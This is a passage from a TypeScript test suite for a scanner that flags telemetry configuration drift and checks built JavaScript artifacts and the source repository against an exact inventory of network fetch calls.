        'main = "src/index.ts"\n[observability]\nenabled = false\n',
      ).some((finding) => finding.code === "PLATFORM_TELEMETRY_DRIFT"),
    );
  });

  test("scans final built artifacts against a separate exact inventory", () => {
    const root = temporaryRoot();
    mkdirSync(join(root, "dist"));
    writeFileSync(join(root, "dist", "client.js"), `
      async function request(url){ return fetch(url.toString()); }
      async function fetchRaw(url){ return fetch(url.toString()); }
    `);
    writeFileSync(join(root, "dist", "observability.js"), `
      async function sendBatch(config){ return fetch(\`\${config.baseUrl}/api/public/ingestion\`); }
    `);
    const result = scanBuiltArtifacts(root);
    assert.deepEqual(result.findings, []);
    assert.equal(result.sinks.length, 3);
  });

  test("the current source repository satisfies the complete gate", () => {
    const result = scanRepository(REPOSITORY_ROOT);
    assert.deepEqual(result.findings, []);
    assert.equal(result.sinks.length, 33);
    assert.equal(result.resources.length, 2);
  });
});
